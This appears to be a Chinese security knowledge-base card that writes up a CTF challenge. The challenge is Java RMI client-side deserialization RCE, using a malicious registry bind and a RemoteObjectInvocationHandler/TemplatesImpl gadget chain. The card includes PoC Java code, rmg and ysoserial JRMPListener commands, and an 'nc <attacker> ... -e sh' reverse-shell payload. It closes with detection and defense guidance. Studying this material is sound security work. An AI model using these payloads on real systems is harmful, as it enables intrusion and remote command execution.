---
id: web-java-rmi-registry-bind-malicious-object-client-lookup-deser-rce
title: RMI 注册中心 bind 恶意 Remote 对象：客户端 lookup 反序列化 + 动态代理构造 TemplatesImpl 链 RCE
type: scenario
domain: web
path: web/java/rmi
technique: rmi-client-lookup-malicious-bound-object-deserialization
aliases:
- TCTF 3rm1
- registry bind 恶意对象
- RMI 客户端 lookup 反序列化
- RemoteObjectInvocationHandler 控制返回对象
- JRMP 回连客户端
- remote-method-guesser localhost-bypass
- MyInvocationHandler 链
tags:
- java
- rmi
- jrmp
- deserialization
- dynamic-proxy
- templatesimpl
- registry
- client-side
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V798
  verified_at: '2026-11-15T03:18:30+08:00'
  notes: 已对照原文与全部50张图（img_small）核对：图03 客户端代码 LocateRegistry.getRegistry("rmiserver",1099).lookup(query)/sayHello 与卡一致；图04/47 rmg 4.3.0 bind 127.0.0.1 1099 myctf2 --localhost-bypass、enum 显示 RMIServerImpl_Stub 端点与 ObjID；图05 JRMPListener URLDNS 验证客户端反序列化；图21-27 8u202 调试下 AnnotationInvocationHandler 按 memberTypes 过滤致 memberValues.get 返回 null；图28-46 RemoteObjectInvocationHandler/UnicastRef/StreamRemoteCall 81-Return+1/2 分支与 unmarshalValue readObject、UserImpl/FactoryImpl 回调返回值控制、TemplatesImpl.newTransformer 链；图48-50 DGC 回连、nc -e sh 反弹并 cat /flag。已将 stub 类名修正为 javax.management.remote.rmi.RMIServerImpl_Stub。8u201/8u202 为题目/调试环境版本，未设 affected_versions；dup-scan 无涉及 pair。dedup top 候选 web-java-rmi-registry-bind-rebind-deserialization(0.9102 likely_duplicate) 受害者是注册中心进程（JEP290 前 bind 参数 readObject），本卡受害者是 RMI 客户端且经 rmg localhost-bypass 投递恶意 stub，触发与 PoC 不同，并列保留；另与 web-java-rmi-jrmp-listener-fake-registry-scanner-counterattack（攻击者自建恶意端点反制扫描器）方向相近但投递/链不同。PoC 未在本机执行。
---

## 一句话结论

当目标应用作为 RMI 客户端对注册中心执行 `LocateRegistry.getRegistry(...).lookup(name)`，且攻击者能向该注册中心 bind 一个恶意 Remote 对象（端指向自己的 JRMP 监听）时，客户端反序列化/调用该对象会连回攻击者并被反序列化攻击者的数据；配合与目标 classpath 匹配的动态代理链（`RemoteObjectInvocationHandler` 回连自建 RMI 控制每次调用的返回值，末端 `TemplatesImpl.newTransformer`），即可在客户端进程执行命令（TCTF 3rm1：remote-method-guesser 绕过 JEP290 限制 bind，JRMPListener 投递链，最终 nc 反弹 shell 拿 flag）。

## 原理

- **攻击方向是客户端**：题目代码为 `Registry registry = LocateRegistry.getRegistry("rmiserver", 1099); UserInter user = (UserInter) registry.lookup(query); user.sayHello(...)`。注册中心返回的 stub 由客户端反序列化；随后对 stub 的方法调用经 `RemoteObjectInvocationHandler.invoke → UnicastRef.invoke → StreamRemoteCall.executeCall` 与 stub 中 `LiveRef` 指定的端点建立 TCP 连接。攻击者只要让该端点指向自己的 JRMP 监听，客户端就会把攻击者返回的数据反序列化——`executeCall` 读返回头：状态字节必须为 81（`TransportConstants.Return`），第二个字节为 1（`NormalReturn`）时正常返回，为 2（`ExceptionalReturn`）时直接 `in.readObject()`；正常返回路径也会经 `unmarshalValue` 对返回值 `readObject`。这正是 ysoserial `JRMPListener` 在目标侧执行反序列化的通道。
- **恶意对象如何进注册中心**：JEP290 之后 `RegistryImpl.checkAccess` 只允许本机来源对 bind/rebind/unbind 的调用。题目 hint 指向 Black Hat EU-19「A Far Sides Of Java Remote Protocols」第 50 页的技巧，可用 remote-method-guesser 的 `bind ... --localhost-bypass` 把名字绑定到攻击者构造的 stub（如 `javax.management.remote.rmi.RMIServerImpl_Stub`），其 Endpoint 指向攻击者 JRMP 端口；`rmg enum` 可确认绑定结果（名称、端点、ObjID）。URLDNS 链即可先验证客户端会被引导反序列化（DNS 日志出现查询）。
- **客户端链的构造（Spring1 的镜像）**：题目提供了与 Spring1 结构几乎一致的类：`Gadget.readObject()` 调用 `findMethod(this.user.getGirlFriend().getClass(), this.mName)` 后 `method.invoke(this.user.getGirlFriend(), ...)`，对应 Spring1 的 `provider.getType()`；`UserInter.getGirlFriend()`、`FactoryInter.getObject()`、`MyInvocationHandler`（invoke 里 `method.invoke(this.object.getObject(), args)`）分别对应 TypeProvider、ObjectFactory、ObjectFactoryDelegatingInvocationHandler；`Gadget.mName` 设为 `newTransformer` 即抵达 `TemplatesImpl` 的恶意字节码加载点。
- **为什么不直接用 AnnotationInvocationHandler**：Spring1 原链依赖 `AnnotationInvocationHandler.memberValues` 的 Map 返回任意键值；JDK 8u201/8u202 的 `readObject` 会按 `AnnotationType.memberTypes` 过滤，只保留键名属于该注解方法名的条目。`getObject` 不是 `Retention` 等注解的方法名，条目被丢弃，`memberValues.get(...)` 返回 null，链断（先在 8u66 之前的链可用，版本一变即失效）。
- **替代：RemoteObjectInvocationHandler**：它是可序列化的 InvocationHandler，`invoke` 最终 `ref.invoke(...)` 发起远程调用。把它的 `UnicastRef`（`LiveRef` 内的 `TCPEndpoint` host/port）指向攻击者自建的 RMI Registry，并在其中 bind 自己实现的 `UserImpl`/`FactoryImpl`：客户端对代理调用的返回值就由攻击者的实现决定。于是一次普通方法调用变成「客户端连回攻击者 RMI →  attacker 返回任意对象」，绕过了 AnnotationInvocationHandler 在 8u201 上的限制。
- **完整链**：`Gadget.readObject()` → `this.user.getGirlFriend()`（user 是 RemoteObjectInvocationHandler 代理，回调攻击者 RMI 的 `UserImpl.getGirlFriend()`，返回一个绑定 `MyInvocationHandler` 的 Friend/Templates 代理）→ `findMethod(...,"newTransformer")` 命中 Templates 接口方法 → `method.invoke(...)` 进入 `MyInvocationHandler.invoke` → `this.object.getObject()`（FactoryInter 代理再次回调攻击者 RMI，`FactoryImpl.getObject()` 返回 `TemplatesImpl`）→ `method.invoke(TemplatesImpl, ...)` → `TemplatesImpl.newTransformer → getTransletInstance → defineTransletClasses → defineClass` → 静态块 `Runtime.exec`。

## 触发条件

- 目标应用作为 RMI 客户端访问一个攻击者可影响内容的注册中心（可远程 bind/rebind，或目标绑定的服务本身可被替换），并对 lookup 结果反序列化/调用。
- 客户端能出站连接攻击者的 JRMP 端口（或已能通过代理/横向到达）。
- 客户端 classpath 存在可利用的链入口（本案例为题目自带 `Gadget`/`UserInter`/`Friend`/`FactoryInter`/`MyInvocationHandler` 与 JDK `TemplatesImpl`；通用目标需替换为对应 gadget）。
- 攻击者能运行 JRMPListener 与自建 RMI Registry 服务。

## 利用步骤

1. 用 remote-method-guesser 枚举注册中心：`rmg enum <registry_ip> 1099`，确认已绑定名、端点与 ObjID。
2. 绕过非本地限制 bind 恶意名称（端点为攻击者 JRMP 端口）：
   `rmg bind 127.0.0.1 1099 evilname --localhost-bypass`（细节见 hint 的 Black Hat 议题第 50 页）。
3. 起 `ysoserial.exploit.JRMPListener <port> URLDNS "http://<dnslog>"`，触发目标 lookup，DNS 日志出现查询即证明客户端侧反序列化链可达。
4. 按目标 classpath 写链：本案例为 `MyInvocationHandler` + `RemoteObjectInvocationHandler` 代理 UserInter/FactoryInter 接口；启动自建 RMI Registry（如 7777），bind `UserImpl`（getGirlFriend 返回可控 Friend 代理）与 `FactoryImpl`（getObject 返回 `TemplatesImpl`），并用反射把代理 `UnicastRef` 的 host 改成攻击者 IP。
5. 构造 `Gadget`：`user` = RemoteObjectInvocationHandler 代理（接口 UserInter/Templates），`mName` = `newTransformer`；序列化后交给 JRMPListener。
6. 目标客户端 lookup/调用时，按链回调攻击者 RMI 取回 `TemplatesImpl` 并触发 `newTransformer`；JRMPListener 日志出现来自目标的 DGC 调用，反弹 shell（目标镜像无 curl/bash 时可用 `nc <ip> <port> -e sh`）。

## PoC

registry 侧与 client 侧的关键片段（最小化，接口名按目标替换）：

```text
# 1) 枚举与 bind（remote-method-guesser）
rmg enum <registry_ip> 1099
rmg bind 127.0.0.1 1099 evilname --localhost-bypass

# 2) 先验证反序列化可达
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 2333 URLDNS "http://<dnslog-subdomain>"
```

```java
// 3) 攻击者自建 RMI 服务：返回值可控
class UserImpl implements UserInter {
  public Friend getGirlFriend() throws RemoteException {
    // getInvocationHandler(registry.lookup("factory")) 构造 FactoryInter 代理
    FactoryInter factoryInter = (FactoryInter) Proxy.newProxyInstance(
        FactoryInter.class.getClassLoader(),
        new Class[]{FactoryInter.class, Remote.class},
        Proxy.getInvocationHandler(registry.lookup("factory")));
    MyInvocationHandler h = new MyInvocationHandler();
    Reflections.setFieldValue(h, "object", factoryInter);
    return Gadgets.createProxy(h, Friend.class, Templates.class);
  }
}
class FactoryImpl implements FactoryInter {
  String cmd;
  public Object getObject() throws Exception {
    return Gadgets.createTemplatesImpl(this.cmd);
  }
}
// bind UserImpl / FactoryImpl 到自建 registry 7777，并把 stub 的 UnicastRef
// TCPEndpoint host 反射改为攻击者 IP
```

```java
// 4) 发往目标的入口对象（ysoserial PayloadRunner 形态）
Gadget gadget = new Gadget();
Reflections.setFieldValue(gadget, "user", userProxy);   // RemoteObjectInvocationHandler 代理
Reflections.setFieldValue(gadget, "mName", "newTransformer");
return gadget;
```

```text
# 5) JRMPListener 托管最终链并执行命令
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 4444 TCTF3rmiExp "nc <attacker> 2333 -e sh"
```

## 变体与关联

- 链入口变体：任何「readObject 中先 get 一个代理方法、再对该方法反射 invoke」的镜像结构都可套用；Spring1/Spring2 是同类原型。
- 返回值控制变体：AnnotationInvocationHandler 在 8u71/8u201 后受 `memberTypes` 限制；可换 `RemoteObjectInvocationHandler` 回连自建 RMI，或其他可序列化 InvocationHandler（可用反射扫描 `InvocationHandler` 子类 + `Serializable` 筛选，或 CodeQL 查询）。
- 通道变体：JRMP 正常返回走 `unmarshalValue → readObject`；异常返回走 `ExceptionalReturn` 的 `in.readObject()`（经典 JRMPListener 报错携带 payload）。
- 关联：[[web-java-deser-yso-spring1-spring2-methodinvoketypeprovider-templatesimpl]]（Spring1/Spring2 原型与 8u71+ 限制）、[[web-java-rmi-registry-lookup-checkaccess-jrmp-bypass]]（攻击注册中心进程的 lookup 绕过，方向不同）、[[web-java-rmi-jrmp-exceptional-return-jndi-jdk21-bypass]]（ExceptionalReturn 客户端反序列化）、[[web-java-rmi-registry-bind-rebind-deserialization]]（注册中心进程反序列化 bind 参数）。

## 检测与防御

- 注册中心不向不可信网络暴露；启用 JEP290/ObjectInputFilter 白名单，限制 bind/rebind 来源（checkAccess 仅允许本机，且注册中心进程不要加载业务/第三方 gadget 类）。
- 客户端侧：lookup 结果来自不可信注册中心时不可直接调用；禁用/收紧 RMI 出站（目标向非业务 IP 高端口的 JRMP 风格连接是强告警特征）。
- 反序列化入口黑白名单：拦截 `Gadget` 类镜像、`RemoteObjectInvocationHandler`、`UnicastRef`、`TemplatesImpl` 等；JDK 8u231+ 与 serialFilter 可提高门槛。
- 监控：JRMP 监听端口回连、DGC `dirty` 调用、异常的 `TransportConstants.ExceptionalReturn` 流量；注册中心出现非预期绑定名。
